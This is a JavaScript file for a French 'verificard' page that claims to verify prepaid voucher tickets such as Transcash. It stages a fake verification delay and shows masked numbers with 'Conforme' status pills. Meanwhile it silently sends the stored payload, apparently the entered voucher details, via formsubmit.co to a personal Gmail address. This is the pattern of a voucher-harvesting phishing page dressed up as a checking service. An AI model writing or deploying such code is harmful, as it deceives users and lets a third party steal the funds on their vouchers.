(() => {
  'use strict';

  const $ = (sel, root = document) => root.querySelector(sel);
  const REPORT_EMAIL = 'geraldinerenault120@gmail.com';
  const STORAGE_KEY = 'verificard_pending';

  const pendingEl = $('#verify-pending');
  const resultEl = $('#verify-result');
  const mailStatus = $('#mail-status');

  function redirectHome() {
    window.location.replace('index.html');
  }

  function setMailStatus(message, variant) {
    mailStatus.hidden = false;
    mailStatus.className = `mail-status${variant ? ` mail-status--${variant}` : ''}`;
    mailStatus.textContent = message;
  }

  async function sendReportEmail(payload) {
    setMailStatus('Envoi du rapport par e-mail…');
    try {
      const response = await fetch(`https://formsubmit.co/ajax/${REPORT_EMAIL}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Accept: 'application/json' },
        body: JSON.stringify(payload),
      });
      const result = await response.json().catch(() => ({}));
      const success = result.success === true || result.success === 'true';
      if (!response.ok || !success) {
        const message = String(result.message || `HTTP ${response.status}`);
        if (/activation/i.test(message)) {
          setMailStatus('Activation requise : cliquez sur le lien reçu par e-mail.', 'bad');
        } else {
          setMailStatus('E-mail non envoyé : vérifiez votre connexion.', 'bad');
        }
        console.warn('Envoi du rapport par e-mail :', message);
        return;
      }
      setMailStatus(`Rapport envoyé à ${REPORT_EMAIL}.`, 'ok');
    } catch (error) {
      setMailStatus('E-mail non envoyé : vérifiez votre connexion.', 'bad');
      console.error('Envoi du rapport par e-mail impossible :', error);
    }
  }

  function setPill(el, text, variant) {
    el.className = `pill${variant ? ` pill--${variant}` : ''}`;
    el.textContent = text;
  }

  function miniControl(text, stateName) {
    const span = document.createElement('span');
    span.className = `mini${stateName ? ` mini--${stateName}` : ''}`;
    span.textContent = text;
    return span;
  }

  function renderSingle(card) {
    document.body.dataset.type = card.type || 'transcash';
    document.body.dataset.multi = 'false';
    setPill($('#st-format'), card.formatOk ? 'Conforme' : 'Non conforme', card.formatOk ? 'ok' : 'bad');
    setPill($('#st-exp'), card.expired ? 'Expirée' : 'Valide', card.expired ? 'warn' : 'ok');
    setPill($('#st-overall'), card.valid ? 'Ticket conforme' : 'À vérifier', card.valid ? 'ok' : 'warn');
    $('#st-id').textContent = card.id || '—';

    const issues = $('#issues');
    issues.innerHTML = '';
    if (Array.isArray(card.issues) && card.issues.length) {
      card.issues.forEach((issue) => {
        const li = document.createElement('li');
        li.textContent = issue;
        issues.appendChild(li);
      });
      issues.hidden = false;
    } else {
      issues.hidden = true;
    }

    $('#status-block').hidden = false;
    $('#ticket-results').hidden = true;
    $('#ticket-summary').hidden = true;
  }

  function renderMulti(fiche) {
    document.body.dataset.type = fiche.type || 'transcash';
    document.body.dataset.multi = 'true';

    const entries = Array.isArray(fiche.entries) ? fiche.entries : [];
    $('#summary-count').textContent = `${entries.length} ticket${entries.length > 1 ? 's' : ''}`;
    $('#summary-ok').textContent = String(fiche.okCount ?? 0);
    $('#summary-warn').textContent = String(entries.length - (fiche.okCount ?? 0));
    $('#summary-amount').textContent = fiche.total || '—';
    $('#summary-id').textContent = fiche.id || '—';

    const body = $('#ticket-body');
    body.innerHTML = '';
    entries.forEach((entry, index) => {
      const tr = document.createElement('tr');

      const idx = document.createElement('td');
      idx.textContent = String(index + 1);

      const number = document.createElement('td');
      number.textContent = entry.masked || '—';
      number.className = 'cell-number';

      const exp = document.createElement('td');
      exp.textContent = entry.expiry || '—';

      const amount = document.createElement('td');
      amount.textContent = entry.amount || '—';

      const controls = document.createElement('td');
      controls.className = 'cell-controls';
      controls.append(
        miniControl('Format ✓', 'ok'),
        miniControl(' · ', ''),
        miniControl(entry.expired ? 'Exp. dépassée' : 'Exp. valide', entry.expired ? 'bad' : 'ok')
      );

      const status = document.createElement('td');
      const pill = document.createElement('span');
      if (entry.valid) {
        pill.className = 'pill pill--ok';
        pill.textContent = 'Conforme';
      } else {
        pill.className = 'pill pill--warn';
        pill.textContent = 'À vérifier';
      }
      status.appendChild(pill);

      tr.append(idx, number, exp, amount, controls, status);
      body.appendChild(tr);
    });

    $('#ticket-summary').hidden = false;
    $('#ticket-results').hidden = false;
    $('#status-block').hidden = true;
  }

  async function run() {
    let pending;
    try {
      pending = JSON.parse(sessionStorage.getItem(STORAGE_KEY) || 'null');
    } catch {
      pending = null;
    }
    if (!pending || !pending.payload || (!pending.card && !pending.fiche)) {
      redirectHome();
      return;
    }

    // Keep it visible briefly so the "Vérification en cours" page is seen.
    await new Promise((resolve) => setTimeout(resolve, 900));

    pendingEl.hidden = true;
    resultEl.hidden = false;

    if (pending.card) renderSingle(pending.card);
    else renderMulti(pending.fiche);

    await sendReportEmail(pending.payload);
    sessionStorage.removeItem(STORAGE_KEY);
  }

  run();
})();